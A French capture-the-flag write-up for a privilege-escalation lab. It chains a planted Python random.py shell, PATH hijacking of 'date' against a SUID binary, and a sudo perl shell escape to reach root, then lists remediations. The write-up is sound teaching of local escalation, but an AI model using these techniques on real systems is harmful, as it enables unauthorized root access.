# Toss a Coin #2

- **Catégorie :** privilege escalation
- **Difficulté :** easy (1000 pts)
- **Cible :** `10.10.0.11` (the_continent)
- **Objectif :** récupérer le `root.txt`
- **Pré-requis :** accès shell en tant que `jaskier` (cf. Toss a Coin #1)
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Shell "jaskier" (obtenu au challenge #1)
  └─> sudo -l : (yen) NOPASSWD sur python3 /home/jaskier/toss-a-coin.py
        └─> Python library hijacking : random.py déposé dans le dossier du script
              └─> shell "yen"  →  binaire SUID root "portal" dans /home/yen
                    └─> portal appelle system("... && date ...") : `date` en chemin relatif
                          └─> PATH hijacking sur `date`  →  shell "geralt"
                                └─> sudo -l : (root) NOPASSWD: /usr/bin/perl (GTFOBins)
                                      └─> sudo perl -e 'exec "/bin/bash";'  →  root  🏁
```

---

## Techniques utilisées

- Énumération des privilèges sudo (`sudo -l`)
- Détournement de module Python (library hijacking via `sys.path[0]`)
- Analyse de binaire (strings / symboles dynamiques)
- Détournement de `PATH` sur un binaire SUID (`system()` + commande en chemin relatif)
- Abus de binaire sudo (GTFOBins - `perl`)
- Élévation de privilèges en cascade (jaskier → yen → geralt → root)

## Outils utilisés

`sudo`, `python3`, `strings`, `bash`, `perl`, `cat`, `id`

---

## 1. Reconnaissance locale - énumération des privilèges sudo

Depuis le shell `jaskier`, vérification des droits sudo :

```bash
sudo -l
```

```
User jaskier may run the following commands on the_continent:
    (yen) /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

**Analyse :** `jaskier` peut exécuter `toss-a-coin.py` **en tant que `yen`**. Le script est en `root:root` (illisible en écriture pour jaskier), mais son **emplacement** est décisif.

```bash
ls -la
```

```
-rw-r--r-- 1 root    root    1430 toss-a-coin.py     # non modifiable
drwxr-xr-x 1 jaskier jaskier 4096 .                  # MAIS le dossier appartient à jaskier
```

Le contenu du script :

```python
import random
song = """..."""
for i in range(10):
    line = random.choice(song.split("\n"))
    print("The line was:\t", line)
```

---

## 2. Pivot vers yen - Python library hijacking

**Principe :** quand on lance `python3 /home/jaskier/toss-a-coin.py`, Python place **le répertoire du script en tête de `sys.path`** (`sys.path[0] = /home/jaskier`). Un module `random.py` présent dans ce dossier est donc importé **avant** le `random` de la bibliothèque standard.

Or `/home/jaskier` appartient à jaskier → on y dépose un faux `random.py` :

```bash
cat > /home/jaskier/random.py << 'EOF'
import os
os.system("/bin/bash")
EOF
```

Déclenchement via la règle sudo :

```bash
sudo -u yen /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

Au `import random`, notre code s'exécute (avant même `random.choice`) et spawn un shell **en tant que yen** :

```bash
id
# uid=1002(yen) gid=1002(yen)
```

> Note : `env_reset` est actif dans sudo, donc `PYTHONPATH` est inutilisable. Le hijack repose uniquement sur `sys.path[0]` (répertoire du script), indépendant de l'environnement.

---

## 3. Le binaire SUID `portal`

Dans le home de yen :

```bash
ls -la /home/yen
```

```
-rwsr-sr-x 1 root root 16872 portal
```

**Analyse :** bit **setuid + setgid root** (`rws`/`rws`) → le binaire s'exécute avec les privilèges de root. Exécution :

```bash
./portal
```

```
I am preparing a portal for you Geralt.
It will be ready in about Wed, 16 Sep 2026 09:44:02 +0000
You just have to wait for it
```

### 3.1 Rétro-ingénierie légère

```bash
strings portal
```

Les chaînes révèlent la logique :

```
setuid  setgid  system  getchar
I am preparing a portal for you Geralt.
/bin/echo -n 'It will be ready in about ' && date --date='next hour' -R
You just have to wait for it
```

Le binaire fait, en substance :

```c
setuid(...); setgid(...);
system("/bin/echo -n 'It will be ready in about ' && date --date='next hour' -R");
```

**La faille :** `system()` lance `/bin/sh -c "..."`. Dans la commande, `echo` est en **chemin absolu** (`/bin/echo`) mais **`date` est appelé sans chemin absolu** → il est résolu via la variable `PATH`.

---

## 4. Pivot vers geralt - PATH hijacking

Puisque `portal` élève les privilèges puis exécute `date` par son nom court, on crée un faux `date` qu'on contrôle et on le place en tête du `PATH` :

```bash
cd /tmp
printf '#!/bin/bash\n/bin/bash -p\n' > date
chmod +x date
export PATH=/tmp:$PATH
~/portal
```

`portal` exécute alors **notre** `/tmp/date` avec les privilèges hérités → nouveau shell :

```bash
id
# uid=1003(geralt) gid=1002(yen) groups=1002(yen)
```

**Analyse :** le binaire faisait un `setuid` vers **geralt** (uid 1003), pas directement root → nouveau palier de la chaîne. `geralt` n'apparaissait même pas dans `/etc/passwd` listé plus tôt (comptes 1000-1002), ce qui confirme un compte volontairement discret.

---

## 5. Élévation finale - sudo perl (GTFOBins)

```bash
sudo -l
```

```
User geralt may run the following commands on the_continent:
    (root) NOPASSWD: /usr/bin/perl
```

**Analyse :** `geralt` peut lancer **`perl` en root, sans mot de passe**. `perl` est un interpréteur → évasion de shell triviale (**[GTFOBins](https://gtfobins.github.io/gtfobins/perl/)**) :

```bash
sudo perl -e 'exec "/bin/bash";'
```

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
```

Le prompt confirme `root@the_continent` → escalade réussie.

---

## 6. Récupération du flag

```bash
cat /root/root.txt
```

```
EPI{********}
```

🏁 **Challenge validé.** Root obtenu.

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais autoriser via sudo un script dont l'utilisateur contrôle le répertoire** : même si le script est en `root:root`, Python importe les modules depuis `sys.path[0]` (le dossier du script). Placer les scripts sudo dans un répertoire non inscriptible par l'utilisateur (ex : `/opt/secure/`, root-owned).
- **Toujours appeler les commandes par leur chemin absolu** dans du code privilégié : `system("date")` est exploitable par PATH hijacking. Utiliser `/usr/bin/date`, ou mieux, éviter `system()`/`popen()` au profit d'`execve` avec un environnement maîtrisé.
- **Proscrire les binaires SUID maison** : `portal` combine setuid root et un appel shell non sécurisé - un anti-pattern classique. Un binaire SUID doit nettoyer son environnement (`PATH`, `IFS`…) et n'exécuter aucune commande externe.
- **Ne pas donner d'interpréteur via sudo** : `perl` (comme `python`, `awk`, `vi`, `less`…) permet une évasion de shell immédiate (GTFOBins). Restreindre sudo au strict nécessaire, jamais un langage complet en root.
- **Principe du moindre privilège en cascade** : chaque maillon (sudo python → SUID → sudo perl) était une règle trop permissive. Une seule aurait suffi à casser toute l'isolation.
